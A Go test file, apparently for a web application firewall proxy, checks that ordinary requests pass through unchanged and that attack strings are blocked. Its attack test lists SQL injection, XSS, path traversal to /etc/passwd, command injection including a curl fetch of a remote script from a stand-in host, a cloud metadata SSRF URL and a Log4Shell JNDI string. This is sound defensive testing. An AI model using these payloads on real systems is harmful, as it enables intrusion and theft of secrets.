package main

import (
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
)

const navegador = "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 Chrome/143.0 Mobile Safari/537.36"

func puerta(t *testing.T) *httptest.Server {
	t.Helper()
	adentro := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		w.Header().Set("X-Vio", r.Header.Get("Fly-Client-Ip")+"|"+r.Header.Get("X-Forwarded-For")+"|"+r.Host)
		_, _ = w.Write(b)
	}))
	t.Cleanup(adentro.Close)
	waf, err := crear()
	if err != nil {
		t.Fatal(err)
	}
	u, _ := url.Parse(adentro.URL)
	s := httptest.NewServer(proteger(waf, u))
	t.Cleanup(s.Close)
	return s
}

func pedir(t *testing.T, s *httptest.Server, metodo, ruta, tipo, cuerpo string) *http.Response {
	t.Helper()
	r, err := http.NewRequest(metodo, s.URL+ruta, strings.NewReader(cuerpo))
	if err != nil {
		t.Fatal(err)
	}
	r.Host = "sospechoso.vigoris.tech"
	r.Header.Set("User-Agent", navegador)
	r.Header.Set("Accept", "*/*")
	r.Header.Set("Fly-Client-Ip", "200.1.2.3")
	r.Header.Set("X-Forwarded-For", "200.1.2.3, 66.1.1.1")
	r.Header.Set("Cookie", "__Host-sesion=a--b;c'1=1")
	if tipo != "" {
		r.Header.Set("Content-Type", tipo)
	}
	res, err := http.DefaultClient.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { res.Body.Close() })
	return res
}

func TestDejaPasarALosVecinos(t *testing.T) {
	s := puerta(t)
	texto := "{\"texto\":\"Gritos; <script>alert(1)</script> ' OR 1=1-- cat /etc/passwd\"}"
	for _, c := range [][4]string{
		{"GET", "/", "", ""},
		{"GET", "/?utm_source=whatsapp&fbclid=IwAR0_x-1", "", ""},
		{"GET", "/.well-known/security.txt", "", ""},
		{"GET", "/api/v1/cerca?lat=-33.451&lon=-70.656&radio=1500", "", ""},
		{"GET", "/api/v1/lugares/eventos?zonas=-33.451%2C-70.656%2C500%3B-33.4%2C-70.6%2C300", "", ""},
		{"GET", "/api/v1/cuenta/google/vuelta?state=aB-_9&iss=https%3A%2F%2Faccounts.google.com&code=4%2F0AbC-_x&scope=openid&authuser=0&prompt=consent", "", ""},
		{"POST", "/api/v1/reportes", "application/json", texto},
		{"POST", "/api/v1/direcciones", "application/json", "{}"},
		{"POST", "/api/v1/fotos?alt=Poste%20%22ca%C3%ADdo%22%3B%20select%20*%20from%20la%20plaza%20--%20ojo", "image/jpeg", "\xff\xd8<?php"},
		{"PUT", "/api/v1/cuenta/contrasena", "application/json", "{}"},
		{"DELETE", "/api/v1/dispositivos/yo", "", ""},
		{"OPTIONS", "/api/v1/cerca", "", ""},
	} {
		r := pedir(t, s, c[0], c[1], c[2], c[3])
		b, _ := io.ReadAll(r.Body)
		if r.StatusCode != 200 || string(b) != c[3] {
			t.Errorf("%s %s: %d", c[0], c[1], r.StatusCode)
		}
		if v := r.Header.Get("X-Vio"); r.StatusCode == 200 && v != "200.1.2.3|200.1.2.3, 66.1.1.1|sospechoso.vigoris.tech" {
			t.Errorf("las cabeceras del proxy cambiaron: %s", v)
		}
	}
}

func TestDejaPasarElControlDeSalud(t *testing.T) {
	s := puerta(t)
	r, _ := http.NewRequest("GET", s.URL+"/api/v1/salud", nil)
	r.Host = "172.19.0.2:8080"
	r.Header.Set("User-Agent", "Consul Health Check")
	res, err := http.DefaultClient.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	if res.StatusCode != 200 {
		t.Errorf("control de salud: %d", res.StatusCode)
	}
}

func TestDejaEntrarALaAplicacion(t *testing.T) {
	s := puerta(t)
	r, _ := http.NewRequest("OPTIONS", s.URL+"/api/v1/reportes", nil)
	r.Header.Set("Origin", "http://tauri.localhost")
	r.Header.Set("Access-Control-Request-Method", "POST")
	r.Header.Set("Access-Control-Request-Headers", "authorization,content-type")
	r.Header.Set("User-Agent", navegador)
	res, err := http.DefaultClient.Do(r)
	if err != nil {
		t.Fatal(err)
	}
	defer res.Body.Close()
	if res.StatusCode != 200 {
		t.Errorf("la app: %d", res.StatusCode)
	}
}

func TestCortaAtaques(t *testing.T) {
	s := puerta(t)
	for _, p := range []string{
		"' OR 1=1--", "1; DROP TABLE usuarios --", "<script>alert('xss')</script>", "<svg/onload=alert(1)>",
		"../../../../etc/passwd", "..\\..\\windows\\win.ini", "; cat /etc/passwd", "$(curl http://x.com/a.sh)",
		"http://169.254.169.254/latest/meta-data/", "${jndi:ldap://x.com/a}",
	} {
		if r := pedir(t, s, "GET", "/?q="+url.QueryEscape(p), "", ""); r.StatusCode != 403 {
			t.Errorf("pasó: %s (%d)", p, r.StatusCode)
		}
		if r := pedir(t, s, "GET", "/api/v1/cerca?lat="+url.QueryEscape(p), "", ""); r.StatusCode != 403 {
			t.Errorf("pasó por la API: %s (%d)", p, r.StatusCode)
		}
	}
	if r := pedir(t, s, "GET", "/.env", "", ""); r.StatusCode != 403 {
		t.Errorf("/.env: %d", r.StatusCode)
	}
}
